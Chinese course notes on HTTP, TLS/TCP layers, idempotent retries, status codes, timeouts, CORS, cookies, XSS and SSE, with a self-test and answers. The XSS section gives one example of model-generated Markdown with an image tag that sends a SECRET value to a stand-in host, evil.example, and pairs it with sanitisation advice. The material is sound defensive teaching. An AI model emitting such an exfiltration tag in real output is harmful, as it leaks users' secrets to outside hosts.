# 01　网络、HTTP 与浏览器安全边界

> 先修位置：主线第 1 阶段开始前。支撑原课 05 W01（HTTP 与 REST）、05 W03（认证授权）、05 W04（WebSocket 与 SSE）、MCP 远程传输和 Agent 外部工具调用。

很多“后端玄学问题”——请求卡住、重复建单、跨域报错、SSE 偶尔断流——都不是框架 bug，而是没分清**网络层、传输层、应用层和浏览器策略层各自保证什么**。

## 1. 四层模型：每一层只兑现自己的承诺

```text
浏览器 fetch / Python httpx
        │  构造方法、URL、Header、Body，处理状态码与超时
        ▼
HTTP（应用层语义：方法、状态码、缓存、内容协商、Cookie）
        │
TLS（机密性、完整性、服务器身份认证；证书链与域名 SNI 匹配）
        │
TCP（可靠、有序的字节流；重传、滑动窗口、拥塞控制；不保证消息边界）
        │
IP / 路由 / DNS（把主机名解析为 IP，把包尽力送达下一跳；UDP 另走无连接模型）
```

**关键推论一：TCP 是字节流，没有“一次 send 对应一次 recv”。** 应用层协议必须自己定义消息边界：HTTP/1.1 用 `Content-Length` 或分块编码（`Transfer-Encoding: chunked`），SSE 用空行分隔事件帧，JSON-RPC over stdio 常用换行分隔 JSON。框架替你做了，但你写自定义协议或 SSE 解析器时必须知道边界在哪里。

**关键推论二：连接断开不代表请求没执行。** 客户端发出 `POST /tickets` 后超时，可能是：
- 请求根本没到服务器（未执行）；
- 服务器已提交数据库事务，但响应包在路上丢了（**已执行**）；
- 服务器执行了一半尚未提交事务，随后回滚（未生效，但可能触发了非事务外部副作用）。

因此**超时后无脑重试非幂等 POST，是重复建单、重复扣款最常见的根因**。安全做法是第 11 篇的“原请求号查状态 / 幂等键重放”。

## 2. HTTP 方法与状态码：语义比“返回 200”更重要

HTTP 方法的两个独立属性经常被混淆：

- **安全（Safe）**：不应改变服务端资源状态，如 `GET`、`HEAD`。注意“安全”是对客户端预期而言，服务端记录访问日志仍算允许副作用。
- **幂等（Idempotent）**：同一请求执行一次和重复执行 N 次，对服务端目标资源产生的**预期效果相同**。`PUT`（整体替换为指定状态）、`DELETE`（删不存在的目标结果仍是已删除）按规范是幂等的；`POST` 默认不幂等。

注意：**幂等 ≠ 返回响应逐字节相同，也 ≠ 内部不执行任何代码。** `DELETE` 第一次返回 200、第二次返回 404 仍然满足幂等；但“创建工单”返回新工单 ID，重试产生第二张工单，就违反幂等。

状态码是通信契约，不是摆设：

| 状态码 | 含义与客户端正确动作 |
| --- | --- |
| 200 / 201 / 204 | 成功；201 表示已创建资源，建议带 `Location`；204 不应带响应体 |
| 400 / 422 | 请求语法或字段契约错误。**不要重试同一份 body**，先修参数 |
| 401 | 未认证或凭证失效：需要重新登录/刷新 token（不是“换个参数再试”） |
| 403 | 已认证但无权限：**重试不会变成有权限** |
| 404 | 资源不存在；在多租户系统里也常用于隐藏“存在但你无权知道”的对象，防枚举 |
| 409 | 状态冲突（版本号不匹配、幂等键被不同参数占用、重复提交冲突）；客户端应重新读取状态 |
| 422 | FastAPI/Pydantic 默认的请求体校验错误码，结构清晰的 `detail` |
| 429 | 限流：查看 `Retry-After`，遵守退避与抖动，**不要瞬时齐射重试** |
| 502 / 503 / 504 | 网关/上游错误：503 服务不可用、504 网关等待上游超时；上游已部分执行的可能仍存在 |

## 3. 超时、重试与背压：所有远程调用的生死线

一个同步调用链 `前端 → FastAPI → Agent → 模型 API` 里，如果**只有最外层设了 10 秒超时，内部 HTTP 客户端默认 60 秒甚至永不超时**，外层断开后内部协程和连接仍在空转。

- **连接超时（connect timeout）**：多久内必须和远端建立 TCP/TLS 连接（内网通常应短，如 1–2s）。
- **读/首字节超时（read / TTFT timeout）**：连接后多久内收到响应数据。流式模型要区分“等首 token 的超时”和“相邻 token 之间的空闲超时”。
- **总截止时间（deadline）**：这次操作最晚在什么墙钟时间必须结束。子调用的超时必须取 `min(自身配置, 剩余截止时间)`。
- **背压（backpressure）**：下游消费慢于上游生产时，限制上游继续堆积。无界队列只是把“内存爆掉”推迟到更晚发生。

实践规则（本项目 `examples/helpdesk.py` 的 `httpx` 调用及实验均已设置显式 timeout）：
1. 任何网络客户端显式声明 timeout，不依赖库默认值。
2. 只对**可重试错误**（连接失败、超时、429、部分 502/503/504）做有上限、带抖动（jitter）的退避，且总尝试受 deadline 约束。
3. 对写操作重试前必须确认幂等保护已就位。

## 4. 浏览器特有的三道闸门：CORS、Cookie 与同源策略

后端开发最容易误判的是：**CORS 不是服务器防火墙，而是浏览器限制网页 JS 读取跨源响应的机制。**

- `curl` 或 Python `httpx` 不受 CORS 限制。服务器开启 CORS，只是给浏览器签发“允许某来源网页读取响应”的许可。
- 跨源请求若带自定义 Header（如 `Authorization`）或 JSON `Content-Type`，浏览器会先发 **OPTIONS 预检（preflight）**，预检不过，真正的 POST 根本不会发出。
- 简单 `GET` 不带自定义头时可能没有预检，但响应缺少 `Access-Control-Allow-Origin`，浏览器仍拦截 JS 读取结果——**请求已到达服务器并执行了！** 所以不能用 CORS 防 CSRF。

Cookie 与令牌：
- `HttpOnly`：JS 读不到 Cookie，降低 XSS 直接偷 token 的风险（但 XSS 仍可以冒充用户在页面里发请求）。
- `Secure`：只在 HTTPS 下发送。
- `SameSite=Lax/Strict`：限制跨站请求携带 Cookie，是防 CSRF 的重要一层；跨站嵌入或特定 OAuth 跳转流程要核对业务流。
- **JWT 放在 `localStorage`**：方便但 XSS 可一次性把 token 偷走并发到外部域名；放 `HttpOnly` Cookie：降低了窃取风险，但必须处理 CSRF（SameSite + CSRF Token/Origin 校验）。

XSS 根因：**把不可信字符串当成 HTML/脚本上下文解析**。LLM 生成的 Markdown 里带 `<img src="https://evil.example/p?d=SECRET">` 或伪造链接，若前端直接 `innerHTML` 渲染，就会变成数据外泄或钓鱼入口。对策是默认文本渲染、使用可信 Markdown 渲染器并配合 HTML 白名单消毒、URL 协议白名单（禁 `javascript:`、限制外域图片）。

## 5. HTTP/1.1、HTTP/2、HTTP/3 与 SSE 实际差异

- **HTTP/1.1 keep-alive**：连接复用省握手，但队头阻塞发生在 TCP 层——前一个慢响应后面的响应都要等。
- **HTTP/2**：单条 TCP 连接上多路复用二进制 stream，缓解 HTTP 层队头阻塞，但 TCP 层丢包队头阻塞仍存在。
- **HTTP/3（QUIC over UDP）**：把可靠传输和流复用移到用户态 QUIC，减少 TCP 丢包队头阻塞，并内建 TLS 1.3。
- **SSE vs WebSocket**：SSE 本质仍是 HTTP 长响应流，单向服务端推送，协议简单、天然过普通 HTTP 代理；WebSocket 是双向全双工帧协议，适合房间聊天/协同编辑，但需要自己管理心跳、重连与房间状态。AI 对话“客户端发一个问题、服务端持续吐 token 和事件”的典型形态，用 **POST + fetch ReadableStream 读 SSE 帧**比原生 `EventSource`（只支持 GET、自定义请求头受限）更可控。

## 6. 动手验证与实验落点

纯函数与网络语义实验见 `examples/principles_lab.py` 中的 `TokenBucket`、`retry_with_budget` 与错误分类测试 `tests/test_helpdesk.py`（用 mock 模拟 429、403、超时、截断，不访问外网）：

```bash
python -m unittest tests.test_helpdesk tests.test_principles_lab -v
```

自测实验：用 FastAPI 写两个端点，一个 `GET /echo` 返回查询参数，一个 `POST /tickets` 不建幂等键。用 `TestClient` 并发发 5 次相同 POST 看产生几条记录，再加上数据库唯一约束看结果差异。

## 7. 闭卷自测

1. 为什么客户端收到 `ReadTimeout` 不能直接断定“工单没创建”？正确补救流程是什么？
2. 浏览器 CORS 预检失败时，目标 POST 一定执行了吗？如果是一个无自定义头的简单跨源 `POST text/plain` 呢？
3. 为什么“清空 `__builtins__` 的 eval”或“把 JSON 解析放在 try 里”都不等于接口安全？
4. SSE 和 WebSocket 在 AI 流式问答中怎么选？为什么不能只用原生 `EventSource` 做带复杂过滤条件的对话请求？
5. `HttpOnly` Cookie 能防住 XSS 带来的全部危害吗？

## 8. 自测参考

1. 超时只说明“客户端在截止时间内没拿到结果”，不知道服务端是否已提交。补救：带稳定 `Idempotency-Key` 重试（服务端按键去重并返回首次结果），或先按业务单号查询状态再决定是否重发。
2. 预检 OPTIONS 失败时真正的非简单请求不会发出；但简单跨源 POST（如 `text/plain`、表单编码）**不会预检，会直接发到服务器**，只是响应可能被浏览器拦截不让 JS 读。所以防 CSRF 必须靠 SameSite、Origin/CSRF Token 校验，不能靠 CORS。
3. 前者仍可借 Python 对象继承图绕过；后者只防语法错误，不防字段类型错误、越界候选 ID 或语义越权。
4. 单向服务端 token/事件流优先 POST SSE（或普通 GET SSE 仅限简单查询）；`EventSource` 只支持 GET，自定义 `Authorization` 头等场景受限，且自动重连若不做幂等/恢复点设计会重复消费。
5. 不能。`HttpOnly` 只阻止 JS 读取 Cookie 值；XSS 仍可在已登录页面上下文里直接调用接口、篡改页面或读取页面上的敏感数据。
